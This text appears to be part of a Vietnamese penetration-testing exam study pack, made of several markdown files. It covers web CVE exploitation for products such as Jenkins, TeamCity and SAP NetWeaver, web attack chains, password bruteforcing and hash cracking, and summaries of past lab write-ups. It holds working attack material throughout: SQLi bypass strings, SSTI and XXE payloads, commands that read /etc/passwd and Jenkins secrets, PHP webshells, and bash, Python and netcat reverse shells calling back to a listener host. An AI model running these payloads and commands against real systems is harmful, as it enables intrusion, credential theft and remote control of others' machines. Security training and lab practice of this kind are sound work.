- Payload thủ công: `%ADd+allow_url_include%3D1+%ADd+auto_prepend_file%3Dphp://input` + body PHP.
- Endpoint mặc định XAMPP: `/php-cgi/php-cgi.exe`.

### 3.10 Jenkins CVE-2024-23897

```bash
curl -s http://<IP>:8080/jnlpJars/jenkins-cli.jar -o jenkins-cli.jar
java -jar jenkins-cli.jar -s http://<IP>:8080 -http help 1 "@/etc/passwd"
java -jar jenkins-cli.jar -s http://<IP>:8080 -http connect-node "@/etc/passwd"
java -jar jenkins-cli.jar -s http://<IP>:8080 -http help 1 "@/var/jenkins_home/secrets/initialAdminPassword"
```

- Đọc `master.key`, `secret.key`, `credentials.xml` -> giải mã credential -> script console RCE.
- Nếu có user: `-auth user:pass`.
- Script console: `/script` -> Groovy `def p = "id".execute(); ...`.

### 3.11 TeamCity CVE-2024-27198

```bash
python3 RCity.py -t http://<IP>:8111 -c id
# hoặc tạo admin:
python3 CVE-2024-27198.py -t http://<IP>:8111 -u newadmin -p 'P@ssw0rd'
```

- Auth bypass REST API -> tạo admin -> RCE qua plugin/debug endpoint.
- Version <= 2023.11.3.

### 3.12 CrushFTP CVE-2024-4040

```bash
python3 CVE-2024-4040.py http://<IP>:8080 --valid_username crushadmin
```

- Auth bypass qua `CrushAuth` cookie + header; đọc file / RCE tùy phiên bản.
- Version v10 trước patch.

### 3.13 VMware ESXi CVE-2024-37085

- Nếu có quyền tạo group trong AD (hoặc domain user) -> tạo group `ESX Admins` và thêm user -> ESXi cấp quyền admin cho group này (mặc định tin tưởng).
- Kiểm tra ESXi version, AD integration.

### 3.14 ServiceNow CVE-2024-4879

- Jelly Template Injection trong UI Macros, unauth RCE (CVSS 9.3).
- PoC: `https://github.com/Brut-Security/CVE-2024-4879` (repo `PoC/CVE-2024-4879`), `0xWhoami35/CVE-2024-4879`.

```bash
nuclei -t servicenow.yaml -l targets.txt
# hoặc
python3 exp.py -i https://<IP>
```

- Nhận diện: header/trang ServiceNow (`ServiceNow`, `/login.do`).

### 3.15 SAP NetWeaver CVE-2025-31324

- Unauth upload file (JSP/WAR) qua `/developmentserver/metadatauploader`.
- PoC: `https://github.com/ODST-Forge/CVE-2025-31324_PoC` (repo `PoC/CVE-2025-31324_PoC`), `sug4r-wr41th/CVE-2025-31324`.

```bash
python3 PoC.py --host <IP> --port 50000 \
  --endpoint /developmentserver/metadatauploader \
  --file shell.jsp --trigger-path /visual_composer/shell.jsp \
  --trigger-host <IP> --trigger-port 50001 --trigger-https
```

- Nhận diện: SAP NetWeaver, port 50000/50001, `/irj/portal`.

## 4. Các chuỗi web thường gặp (từ bài cũ của bạn)

### 4.1 SQLi -> login bypass -> admin -> template RCE

```text
username: admin' -- -
password: admin (bất kỳ)
# hoặc
admin' OR 1=1 -- -
```

Sau khi vào admin:
- Template editor (PHP eval / Smarty / Twig / Jinja2) -> chèn webshell.
- Upload plugin/theme -> webshell.
- Chức năng backup/restore -> ghi file.
- Chức năng diagnostics/ping -> command injection.

### 4.2 SQLi -> sqlmap -> os-shell

```bash
sqlmap -r request.txt --batch --dbs
sqlmap -r request.txt --os-shell
sqlmap -r request.txt --file-read=/etc/passwd
sqlmap -u "http://<IP>/path?param=1*" --dump -D <db> -T <table>
```

### 4.3 SSTI

Jinja2 (Python/Flask):

```text
{{7*7}}
{{config}}
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("id").read()}}{% endif %}{% endfor %}
```

FreeMarker (Java):

```text
${"freemarker.template.utility.Execute"?new()("id")}
```

Twig/Smarty: tra PayloadsAllTheThings.

### 4.4 SSRF -> LFI -> config -> login -> RCE

- Chức năng fetch URL: thử `http://127.0.0.1:PORT/`, `http://localhost:PORT/`.
- Đọc JS tìm endpoint nội bộ (`/internal/archive?path=`).
- Dùng SSRF đọc `file:///etc/passwd`, `config/portal.ini`.
- Lấy creds -> login admin -> chức năng diagnostics/ping -> command injection (`127.0.0.1 | id`).
- Gopher SSRF -> Redis -> cron/authorized_keys (Gopherus).

### 4.5 XXE -> JWT key -> role admin -> SSTI

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/secrets/jwt.key">]>
<root><data>&xxe;</data></root>
```

- Lấy key -> sửa JWT payload `role: admin` -> ký lại -> gửi cookie `auth_token`.
- Vào admin -> SSTI -> RCE.

### 4.6 GraphQL hidden mutation -> upload bypass -> RCE

- Introspection: `{"query":"{__schema{types{name fields{name}}}}"}`.
- Mutation ẩn (`hiddenRoleSync`) -> role admin.
- Upload webshell, sửa `Content-Type: image/jpeg` -> bypass.
- Truy cập file -> RCE.

### 4.7 File upload bypass

- Đổi `Content-Type` sang `image/jpeg`, `image/png`, `application/pdf`.
- Đổi tên: `shell.php.jpg`, `shell.phtml`, `shell.phar`, `shell.php5`, `.htaccess`.
- Magic bytes: thêm `GIF89a;` đầu file PHP.
- Upload ZIP -> giải nén (zip-slip) ghi file ra ngoài.
- Nếu lọc extension: thử double extension, null byte (cũ), `;` trên IIS, `%00`.

### 4.8 LFI / PHP filter chain

```text
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/convert.base64-encode/resource=config.php
```

RCE bằng filter chain (PHP >= 7): dùng `https://github.com/synacktiv/php_filter_chain_generator` (repo `PoC/php_filter_chain_generator`).

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
```

### 4.9 S3 bucket / cloud

- Tìm URL S3 trong source/JS.
- `curl https://BUCKET.s3.amazonaws.com/` -> XML liệt kê file.
- Tải `.env`, `Notice.txt`, backup -> credential.
- Nếu bucket ghi được: upload file/webshell (tùy ứng dụng).

### 4.10 Password-protected zip / Keepass / PDF metadata

```bash
zip2john file.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
keepass2john db.kdbx > kp.hash
john --wordlist=/usr/share/wordlists/rockyou.txt kp.hash
exiftool file.pdf
```

- `exiftool` tìm author/username -> tạo username list.
- Nội dung PDF/zip có mật khẩu mặc định, quy tắc đặt tên user.

## 5. CMS / sản phẩm khác

```bash
# WordPress
wpscan --url http://<IP>/blog/ -e ap,p,cb,dbe,bf,u --plugins-detection mixed

# Joomla
joomscan -u http://<IP>
searchsploit joomla <version>

# Drupal
droopescan scan drupal -u http://<IP>
searchsploit drupal <version>

# Các CMS khác: RiteCMS, WBCE, Chamilo, Codiad, GetSimple, OpenEMR, MantisBT, FreePBX, Webmin, Nagios XI, rConfig, Wing FTP, HFS, Abyss...
searchsploit <name> <version>
```

Với từng sản phẩm: kiểm tra version ở footer/header/`/admin`, rồi `searchsploit` + PoC.

## 6. Web shell / reverse shell nhanh

```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_REQUEST['cmd']); ?>
<?php $s=fsockopen("<LHOST>",<LPORT>);proc_open("/bin/bash",[$s,$s,$s],$p); ?>
```

```bash
# Bash
bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'
# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<LHOST>",<LPORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
# NC
nc -e /bin/bash <LHOST> <LPORT>
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <LHOST> <LPORT> >/tmp/f
```

## 7. Quyết định nhanh: thấy gì -> thử gì

| Dấu hiệu | Thử |
|---|---|
| PHP + session upload progress | PHP2Shell CVE-2026-109618 |
| IIS + ASP.NET | NemesIIS CVE-2026-142748 |
| GitLab | CVE-2026-85706 file read |
| Next.js | CVE-2025-29927 header, React2Shell |
| Tomcat | manager default, CVE-2025-24813 |
| Roundcube | CVE-2025-49113 |
| Craft CMS | CVE-2025-32432 |
| Jenkins | CVE-2024-23897, script console |
| TeamCity | CVE-2024-27198 |
| CrushFTP | CVE-2024-4040 |
| WordPress plugin lạ | wpscan, searchsploit, LFI/RCE |
| Joomla 4.2.x | CVE-2023-23752 |
| Drupal 7.x | Drupalgeddon2 |
| Upload ảnh | đổi Content-Type, double ext, webshell |
| Chức năng fetch URL | SSRF, đọc file nội bộ |
| Chức năng ping/diagnostics | command injection `; | & $()` |
| Template/editor | SSTI / PHP eval / webshell |
| XML upload | XXE |
| JWT cookie | weak key, alg none, JKU, sửa role |
| GraphQL | introspection, hidden mutation |
| S3 bucket | `.env`, Notice, credentials |
| Backup/config | `wp-config.php.bak`, `config.php.bak`, `.git` |

## 8. Lưu ý

- Luôn thử `http://` và `https://`; kiểm tra redirect.
- Không enum vhost/subdomain theo đề; nhưng vẫn đọc source/JS để tìm path.
- Lưu response/request vào file để đưa vào báo cáo.
- Với CVE cần version: xác định version chính xác trước khi dùng PoC.
- Nếu PoC không chạy: kiểm tra dependency (`pip install requests`), đường dẫn, tham số; đọc README repo.


---
# FILE: 07_BRUTEFORCE_CRACKING.md
---

# 07. BRUTEFORCE / HASH CRACKING (TIMEBOX 5 PHÚT)

> Đề: bruteforce dưới 5 phút (nếu thử), máy yếu dưới 10 phút.
> Ưu tiên: default creds -> credential reuse -> wordlist nhỏ -> rockyou có giới hạn.
> Luôn dùng `timeout` và `-f` để dừng khi thành công. Tránh lockout.

## 1. Chuẩn bị wordlist

```bash
# Bản giải nén sẵn trong OnThi_2026
ls -lh /home/kali/OnThi_2026/wordlists/
# /home/kali/OnThi_2026/wordlists/rockyou.txt
# /home/kali/OnThi_2026/wordlists/top10k.txt
# /home/kali/OnThi_2026/wordlists/top1k.txt

# Hoặc giải nén từ hệ thống
ls -lh /usr/share/wordlists/rockyou.txt*
sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz
# Tạo list nhỏ để chạy nhanh
head -n 10000 /usr/share/wordlists/rockyou.txt > /tmp/top10k.txt
head -n 1000  /usr/share/wordlists/rockyou.txt > /tmp/top1k.txt
# Wordlist có sẵn
ls /usr/share/dirb/wordlists /usr/share/dirbuster/wordlists /usr/share/john/password.lst
```

Tạo username/password từ recon:

```bash
cewl http://<IP> -w /tmp/cewl.txt -d 2 -m 4
# kết hợp tên user, năm, mùa, công ty...
```

Default creds nhanh (thử trước khi brute):

```
admin/admin, admin/password, admin/admin123, admin/123456
root/root, root/toor, root/password
tomcat/s3cret, tomcat/tomcat
user/user, student/student, guest/guest
ftp/ftp, anonymous/anonymous
sa/sa, postgres/postgres, mysql/mysql
```

## 2. Hydra

### SSH

```bash
timeout 300 hydra -l <USER> -P /usr/share/wordlists/rockyou.txt ssh://<IP> -t 4 -f -V
timeout 300 hydra -L users.txt -p 'Password123' ssh://<IP> -t 4 -f -V
timeout 300 hydra -l <USER> -P /tmp/top1k.txt ssh://<IP> -t 4 -f -V
```

- `-t 4` với SSH để tránh bị chặn.
- `-f` dừng khi tìm thấy.
- `-e nsr` thử empty/same/reverse (có thể thêm).

### FTP

```bash
timeout 300 hydra -l <USER> -P /tmp/top10k.txt ftp://<IP> -t 4 -f -V
timeout 300 hydra -L users.txt -P pass.txt ftp://<IP> -t 4 -f -V
```

### HTTP POST login

```bash
timeout 300 hydra -l admin -P /tmp/top1k.txt \
  http://<IP>/login.php \
  -s 80 \
  http-post-form "/login.php:username=^USER^&password=^PASS^:F=Invalid credentials" \
  -t 10 -f -V
```

Xem source/form để lấy đúng tên field và chuỗi báo lỗi (`F=...`).

### HTTP Basic Auth

```bash
hydra -l admin -P /tmp/top1k.txt http-get://<IP>/admin -t 10 -f -V
```

### MySQL / MSSQL

```bash
timeout 300 hydra -l root -P /tmp/top10k.txt mysql://<IP> -t 4 -f -V
timeout 300 hydra -l sa -P /tmp/top10k.txt mssql://<IP> -t 4 -f -V
```

### RDP

```bash
timeout 300 hydra -l administrator -P /tmp/top1k.txt rdp://<IP> -t 4 -f -V
```

## 3. NetExec (nxc) spray / login

```bash
# SMB local/domain
nxc smb <IP> -u <USER> -p <PASS>
nxc smb <IP> -u <USER> -p <PASS> --local-auth
nxc smb <IP> -u users.txt -p 'Password123' --continue-on-success
nxc smb <IP> -u users.txt -p pass.txt --no-bruteforce --continue-on-success

# WinRM / RDP / LDAP / FTP / SSH / MSSQL
nxc winrm <IP> -u users.txt -p 'Password123' --continue-on-success
nxc rdp <IP> -u <USER> -p <PASS>
nxc ldap <DC> -u users.txt -p 'Password123' --continue-on-success
nxc ftp <IP> -u users.txt -p pass.txt
nxc ssh <IP> -u users.txt -p pass.txt
nxc mssql <IP> -u sa -p pass.txt
```

- Kiểm tra policy trước khi spray: `nxc smb <DC> --pass-pol` / `nxc ldap <DC> -u user -p pass --pass-pol`.
- `--continue-on-success` để không dừng ở user đầu tiên.
- Với file user+pass ghép cặp: `--no-bruteforce`.

## 4. Hashcat / John

### Các mode hashcat hay dùng

| Hash | hashcat mode |
|---|---|
| NTLM | `-m 1000` |
| NetNTLMv2 | `-m 5600` |
| AS-REP (Kerberos 5 etype 23) | `-m 18200` |
| Kerberoast (RC4) | `-m 13100` |
| Kerberoast (AES) | `-m 19600` / `-m 19700` |
| JWT HS256 | `-m 16500` |
| md5crypt | `-m 500` |
| sha512crypt | `-m 1800` |
| bcrypt | `-m 3200` |
| SSH private key | `-m 22921` (mới) / `ssh2john` |

### Lệnh mẫu

```bash
hashcat -m 1000 ntlm.txt /usr/share/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
hashcat -m 5600 netntlmv2.txt /usr/share/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --format=NT hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --show hashes.txt
```

### File hash (zip, keepass, pdf, ssh)

```bash
zip2john file.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
keepass2john db.kdbx > kp.hash
john --wordlist=/usr/share/wordlists/rockyou.txt kp.hash
pdf2john file.pdf > pdf.hash
john --wordlist=/usr/share/wordlists/rockyou.txt pdf.hash
ssh2john id_rsa > ssh.hash
john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
```

### Online cracking (được tra Internet)

- https://crackstation.net/
- https://hashes.com/en/decrypt/hash
- https://www.md5decrypt.org/

## 5. Timebox và tránh lockout

- Luôn bọc `timeout 300 ...`.
- Với SSH: `-t 4`; với HTTP: `-t 10`; RDP: `-t 2-4`.
- Kiểm tra `pass-pol` trước khi spray; nếu lockout threshold thấp -> chỉ thử 1-2 password phổ biến.
- Nếu đã có credential ở máy khác: thử lại trước khi brute.
- Nếu brute quá 5 phút không ra: dừng, chuyển hướng khác (CVE, config, share).
- Ghi lại username/password tìm được vào notes ngay.

## 6. Kiểm tra nhanh default creds (script)

```bash
cat > /tmp/creds.txt <<'EOF'
admin:admin
admin:password
admin:admin123
admin:123456
root:root
root:toor
tomcat:s3cret
student:student
guest:guest
ftp:ftp
EOF
hydra -C /tmp/creds.txt ssh://<IP> -t 4 -f -V
hydra -C /tmp/creds.txt ftp://<IP> -t 4 -f -V
nxc smb <IP> -u <USER> -p <PASS> --local-auth
```

## 7. Lưu ý

- `rockyou.txt` có thể chưa giải nén; kiểm tra `ls`.
- Với hash NTLM từ `secretsdump`, dùng `-m 1000`.
- Với NetNTLMv2 bắt được qua responder/ntlmrelayx, dùng `-m 5600`.
- Khi crack xong: thử ngay credential đó trên các dịch vụ (SSH, SMB, WinRM, RDP, web admin, AD).


---
# FILE: 08_LAB_THAM-KHAO.md
---

# 08. LAB / WRITEUP THAM KHẢO & ĐỐI CHIẾU BÀI CŨ

## 1. Lab/writeup mới (2026) có kịch bản gần nhất

### 1.1 Home Lab 1: Isolate - Elmehdi Laassiri (07/2026)

- URL: https://elmehdilaassiri.github.io/posts/HomeLab1-Isolate/
- 7 máy: 6 attack targets + CA01 (ADCS), 2 subnet (DMZ + internal), pivot bằng Ligolo-ng.
- Chuỗi:
  - **WEB01**: Next.js/React Server Components -> CVE-2025-55182 React2Shell -> user -> **CopyFail CVE-2026-31431** -> root -> Ligolo-ng.
  - **Box 2**: Drupalgeddon2 (CVE-2018-7600) -> www-data -> **DirtyFrag CVE-2026-43284** -> root.
  - **Box 3**: WordPress plugin Backup Migration CVE-2023-6553 (LFI + PHP filter chain) -> www-data -> SUID find.
  - **Box 4**: NFS no_root_squash + Samba CVE-2007-2447 + Redis unauth + sudo nano -> nhiều đường root; share chứa credential Windows (zip có mật khẩu).
  - **Box 5 (Windows)**: svc_backup -> WinRM -> unquoted service path -> Administrator -> RDP -> **RoguePlanet CVE-2026-50656** -> SYSTEM.
  - **Box 6 (DC)**: domain user -> **ADCS ESC8** (PetitPotam + ntlmrelayx -> CA01 `/certsrv/` -> cert DC01$ -> PKINIT -> DCSync).
- Đây là lab **rất sát đề** (6 target, 4 Linux + 2 Windows/AD, DMZ -> internal, kernel LPE mới, DLL/service, ADCS).
- Học từ lab này:
  - Quy trình Ligolo-ng + `listener_add` cho relay/coerce.
  - ESC8 cần CA khác máy DC (tránh NTLM reflection).
  - CopyFail/DirtyFrag thay thế cho kernel exploit cũ.
  - Windows: WinRM -> service -> RDP -> kernel.

### 1.2 Nakasendo - Red Team Lab

- URL: https://r00tven0m.github.io/posts/Nakasendo/
- DMZ Tomcat Manager (WAR) -> LOCAL SERVICE -> SeImpersonate (EfsPotato) -> SYSTEM -> dump hash -> Ligolo-ng -> pass-the-hash -> internal -> BloodHound -> GPO abuse (pyGPOAbuse) -> targeted Kerberoasting -> constrained delegation -> DA.
- Học: chuỗi Tomcat -> SeImpersonate -> pivot -> AD; rất giống phần Windows/AD.

### 1.3 HTB Checkpoint (BadSuccessor dMSA)

- URL: https://adhyanagarwal.com/writeups/checkpoint
- Server 2025 + BadSuccessor; VS Code extension (.vsix) -> foothold; dMSA -> Domain Admin; memory dump.
- Học: cách dùng `nxc ldap -M badsuccessor`, kiểm tra quyền `CreateChild` trên OU, dMSA attributes.

### 1.4 HTB Darkness (Certighost + TeamCity)

- URL: https://havocsec.dev/pentesting/hackthebox/
- TeamCity 2026 deserialization -> domain user -> **Certighost CVE-2026-54121** -> cert DC01$ -> DCSync -> WinRM.
- Học: Certighost thực chiến, kết hợp TeamCity CVE.

### 1.5 HTB VulnCicada (ESC8 + Kerberos relay)

- URL: https://blog.thepentesting.ninja/htb-vulncicada
- NTLM bị tắt -> Kerberos relay (krbrelayx + DNS trick) -> ESC8 -> cert DC -> DCSync.
- Học: biến thể ESC8 khi NTLM bị hạn chế.

### 1.6 VulnLab Bruno (zip-slip -> DLL hijack -> RBCD)

- URL: https://medium.com/@kankojoseph/bruno-vulnlab-write-up-d3f8a80dc20e
- Ứng dụng .NET giải nén ZIP bằng `Path.Combine` (zip-slip) -> ghi DLL vào app dir -> DLL search path hijack -> service user -> RBCD -> Administrator.
- Học: DLL hijacking qua zip-slip, RBCD; rất sát chủ đề "DLL hijacking" của đề.

### 1.7 Hack Smarter Kiosk (unquoted service + SeImpersonate + DLL plugin)

- URL: https://www.jimmexploit.blog/blog/hack-smarter-kiosk
- HTA kiosk escape -> credentials -> svcuser -> unquoted service path -> dh_admin -> SeImpersonate (SigmaPotato) -> Administrator -> scheduled task DLL.
- Học: service/DLL/SeImpersonate trên Windows.

### 1.8 Hack Smarter SysAdmins (CVE-2025-32463 sudo chroot)

- URL: https://0xb0b.gitbook.io/writeups/hack-smarter-labs/2026/sysadmins
- SNMPv3 -> SSH -> sudo 1.9.16p2 -> CVE-2025-32463 -> root.
- Học: kiểm tra `sudo -V` và dùng PoC `sudo-chwoot.sh`.

### 1.9 TryHackMe CVE-2026-46300 Fragnesia

- URL: https://tryhackme.com/room/cve202646300
- Học: cách build/chạy Fragnesia, lưu ý namespace-root vs host-root, chạy `/usr/bin/su` sau PoC.

### 1.10 Các lab khác cùng chủ đề

- HTB / VulnLab / Hack Smarter 2026 có nhiều box dùng: CopyFail, DirtyFrag, RoguePlanet, TrustedHive, Dark Elevator, Certighost, BadSuccessor, ESC8, DLL hijack.
- Dùng `searchsploit` + GitHub + Google với từ khóa: `"CVE-2026-31431" writeup`, `"CVE-2026-43503" writeup`, `"Certighost" writeup`, `"BadSuccessor" lab`.

## 2. Đối chiếu với các bài bạn đã làm (trong file zip cũ)

### 2.1 Extra Lab 01

- SMB share -> credential IT -> FTP.
- WordPress `/blog` + `wp-config.php.bak` -> DB -> Adminer -> tạo admin -> sửa plugin Hello -> webshell -> SSH wp_user -> **DirtyFrag** -> root.
- FTP upload -> `/backup` copy file -> webshell -> copy SSH key vào `/root/.ssh/authorized_keys`.
- SQLi time-based -> sqlmap `--os-shell` -> webshell.
- Wing FTP Server admin/admin -> Metasploit `wing_ftp_admin_exec` -> SYSTEM.
- Joomla 3.6.3 (CVE-2016-8870/8869) -> admin -> webshell.
- WBCE 1.6.1 -> upload reverse shell -> **CopyFail**.
- Windows CVE-2016-0051 (exploit-db 39788) -> SYSTEM.
- WordPress simple-file-list plugin -> RCE -> SUID bash -> root.
- Học lại: SMB share, wp-config backup, Adminer, FTP upload + LFI, sqlmap os-shell, Joomla/WBCE plugin, CopyFail/DirtyFrag.

### 2.2 Extra Lab 02

- RiteCMS 3.0 -> admin/admin không được -> NFS mount `/mnt/backup` -> screenshot lộ creds -> admin -> File manager -> reverse shell.
- OpenLiteSpeed 7080 admin/123456 -> External App Command -> reverse shell.
- Struts2 REST showcase (exploit-db 41570) -> RCE.
- IPFire 2.15 (Metasploit `ipfire_bashbug_exec`) -> root.
- MantisBT 2.3.0 (exploit-db 48818) -> root.
- Học lại: NFS, LiteSpeed, Struts2, MantisBT, IPFire.

### 2.3 Extra Lab 03

- SNMP -> credential `kiero/B@ckup2025!`.
- MantisBT -> root.
- SQLi -> sqlmap os-shell -> kernel 4.4.0-81 Ubuntu 16.04 -> exploit-db 45010 (compile trong Docker) -> root.
- FreePBX 13 -> PwnKit -> root.
- Webmin 1.890 -> Metasploit `webmin_backdoor` -> root.
- Học lại: SNMP, kernel cũ, PwnKit, Webmin.

### 2.4 Extra Lab 04

- SMB backup share -> note.txt -> student01 creds -> SSH -> `.bash_history` -> `/home/root.sh` ACL cho www-data -> đọc root.sh -> root.
- ACL /home/student cho www-data -> đọc `id_rsa` -> SSH student -> `/etc/pam.d/su` cho phép `su` không password -> root.
- WordPress Site Import 1.0.1 LFI -> wp-config -> creds -> admin -> plugin webshell -> PwnKit.
- PHP File Vault 0.9 (exploit-db 40163) -> `/etc/nginx/htpasswd` -> john -> backupuser -> **CopyFail**.
- `/database/config.php.txt` -> admin creds -> exploit-db 49494 -> www-data -> Python `cap_chown` -> sửa `/etc/passwd` -> root.
- GetSimple CMS -> API key -> user lucky -> hash -> crackstation -> password123 -> exploit-db 51475 -> www-data -> sudo apache2 -> CopyFail.
- Học lại: ACL, SSH key, PAM su, LFI, cap_chown, CopyFail.

### 2.5 Extra Lab 05

- TEMPLATE-PACK zip (john) + PDF metadata (exiftool) -> username list -> hydra SSH -> james.w -> Keepass `database.kdbx` -> john -> root password.
- WBCE 1.6.1 -> admin/reset123 -> Language upload reverse shell -> CopyFail.
- Học lại: zip/keepass cracking, exiftool, username generation, hydra.

### 2.6 Extra Lab 06

- Path traversal `/file.php?file=../../../../etc/passwd` -> exploit-db 41154 -> root.
- rConfig (exploit-db 48261) -> root.
- CopyFail -> root.
- S3 bucket / API token -> SSH -> CopyFail.
- Học lại: path traversal, rConfig, CopyFail, S3.

### 2.7 Extra Lab 07

- SMB `share` -> `mount.cifs` chứa creds student.
- Shellshock (exploit-db 34900) -> www-data.
- Drupalgeddon2 -> apache -> gawk `cap_dac_read_search` -> đọc `/etc/sudoers`, `initialAdminPassword` -> Jenkins 8080.
- SQLi `forum.php` -> bảng ssh_users -> SSH.
- Học lại: SMB, Shellshock, Drupal, capabilities, Jenkins, SQLi.

### 2.8 Extra Lab 08

- Tomcat manager tomcat/s3cret -> WAR reverse shell -> PwnKit -> root.
- Codiad admin/admin -> upload shell -> tar `cap_dac_override` -> ghi `/etc/passwd` -> root.
- Học lại: Tomcat WAR, Codiad, capabilities/tar.

### 2.9 Extra Lab 09

- Argus DVR hash -> decode -> evil-winrm -> SeImpersonate -> GodPotato -> SYSTEM.
- Chamilo 1.11.34 (exploit-db 52083) -> webshell -> SSH private key -> rbash `man man` -> `/home/update` -> root password.
- WordPress Tatsu 3.3.8 (exploit-db 52260) -> webshell -> openssl SUID -> ghi `/etc/passwd` -> root.
- Nagios XI -> root.
- Học lại: Windows SeImpersonate, Chamilo, rbash escape, SUID openssl, Nagios.

### 2.10 Homework (z2) - các kỹ thuật đã gặp

- MySQL bruteforce -> đổi password helpdesk -> SSH -> cron script ghi được -> SUID bash.
- ProFTPd 1.3.5 mod_copy -> www-data -> Webmin demo creds -> Webmin RCE -> root.
- Upload PDF/Content-Type bypass -> webshell -> SUID vi -> root.
- GitLab Exiftool RCE -> git SUID.
- Drupal 9 CVE-2022-24637 -> mysql -> credential `tracking` -> docker -> root.
- Joomla 4.2.7 CVE-2023-23752 -> MySQL -> tạo user -> template webshell -> SUID bash.
- Backup `users.sql.bak` -> mass assignment `role=admin` -> command injection -> root.
- ExifTool CVE-2021-22204 -> pixelvault.
- SQLi -> OpenEMR -> CVE-2021-3493 (overlayfs).
- CVE-2018-18955 (userns) -> root.
- uftpd dir traversal -> RCE.
- FUDforum (exploit-db 47650) -> webshell -> reverse shell.
- Abyss Web Server console -> document root -> VNC password -> VNC.
- Jenkins 2.150.1 `jenkins_metaprogramming` -> LXC privesc.
- HFS 2.3 -> Rejetto HFS -> unquoted service -> Wise.exe -> user help -> RDP.
- GraphQL hidden mutation -> upload Content-Type bypass -> RCE.
- XXE -> JWT key -> role admin -> SSTI Jinja2 -> RCE.
- Graylog -> JNDI (RogueJndi) -> API token -> jq cron injection -> SSH key -> crontab sudo -> SUID bash.
- CVE-2026-43503 DirtyClone -> root.
- systemd `systemctl link` -> root.
- CVE-2025-32463 sudo chroot (SysAdmins).
- CVE-2026-46300 Fragnesia.
- CVE-2026-50656 RoguePlanet.
- BadSuccessor (nếu có).
- CVE-2026-50343 Dark Elevator.
- CVE-2026-54121 Certighost.
- CVE-2025-33073 NTLM reflection.
- CVE-2026-70229 LDAP Switcheroo.

### 2.11 OSWA final (2026)

- SQLi login bypass (`admin' -- -`) -> template PHP/SSTI -> RCE.
- SSRF -> đọc `config/portal.ini` -> admin login -> diagnostics command injection -> RCE.
- GraphQL introspection -> mutation `hiddenRoleSync` -> upload Content-Type bypass -> webshell.
- XXE -> đọc `/app/secrets/jwt.key` -> sửa JWT role admin -> SSTI Jinja2 -> RCE.
- Học lại: chuỗi web hiện đại, JWT, XXE, SSTI, GraphQL.

## 3. Kết luận ôn tập

- Bạn đã làm rất nhiều dạng web + Linux privesc + một phần Windows. Điểm cần bổ sung cho đề 2026:
  1. **Pivot 2 lớp** thành thạo (Ligolo-ng + listener_add, SSH chain, Chisel).
  2. **Kernel LPE mới**: CopyFail, DirtyFrag, Fragnesia, DirtyClone.
  3. **Windows service/DLL**: unquoted, weak ACL, DLL hijacking, SeImpersonate.
  4. **AD mới**: ADCS ESC8/ESC1, BadSuccessor, Certighost, LDAP Switcheroo, NTLM reflection, RBCD.
  5. **Web CVE 2024-2026**: PHP2Shell, NemesIIS, GitLab, React2Shell, Next.js, Tomcat, Craft, Roundcube, TeamCity, Jenkins, CrushFTP.
- Ôn theo checklist `09_CHECKLIST_NGAY-THI.md` và thực hành lại các PoC trong `PoC/`.

## 4. Từ khóa tra cứu Internet nhanh (được phép tra cứu, không dùng AI)

- Tìm PoC/writeup CVE: `"CVE-2026-xxxxx" writeup`, `"CVE-2026-xxxxx" PoC github`, `site:github.com "CVE-2026-xxxxx"`.
- Tìm exploit local: `searchsploit <product> <version>`; https://www.exploit-db.com/
- Tổng hợp PoC: https://pocindex.io/CVE-2026-xxxxx ; https://github.com/MzHmO/Exploit-Street (Windows LPE).
- Lab/writeup 2026: thêm `"writeup"`, `"walkthrough"`, `"HTB"`, `"VulnLab"`, `"Hack Smarter"`, `"TryHackMe"`.
- Windows/AD: `"BadSuccessor" writeup`, `"Certighost" writeup`, `"LDAP Switcheroo" PoC`, `"NTLM reflection CVE-2025-33073"`.
- Linux kernel: `"CopyFail" writeup`, `"DirtyFrag" writeup`, `"Fragnesia" writeup`, `"DirtyClone" writeup`.
- Web: `"PHP2Shell" PoC`, `"NemesIIS" PoC`, `"React2Shell" PoC`, `"GitLab CVE-2026-85706"`.
- GTFOBins: https://gtfobins.org/ ; HackTricks: https://hacktricks.wiki/ ; PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings ; LOLBAS: https://lolbas-project.github.io/ ; LOLDrivers: https://www.loldrivers.io/ .
- AD: BloodHound docs, The Hacker Recipes (https://www.thehacker.recipes/), adsecurity.org, SpecterOps blog (ADCS/ESC).
- Kerberos/ADCS: `certipy-ad -h`, `impacket-<tool> -h`, `nxc <proto> -h`.

Khi tra được PoC: kiểm tra version/điều kiện, đọc README, ưu tiên PoC đơn giản (Python/C) trước khi dùng PoC phức tạp (C++/MSVC).


---
# FILE: 09_CHECKLIST_NGAY-THI.md
---

# 09. CHECKLIST NGÀY THI & ONE-LINER

> **Ưu tiên mở `00_MASTER_STEP_BY_STEP.md` trước.** File này là checklist nhanh; master là lộ trình tuần tự đầy đủ.

## 0. Trước khi vào phòng thi (5 phút)

```bash
# 0. Nạp PATH (sshpass, sshuttle, adb, ligolo, chisel)
source /home/kali/OnThi_2026/env.sh

# 1. Kiểm tra mạng
ip a; ip route; cat /etc/resolv.conf

# 2. Kiểm tra tool/PoC
ls -lh /home/kali/OnThi_2026/tools/ligolo
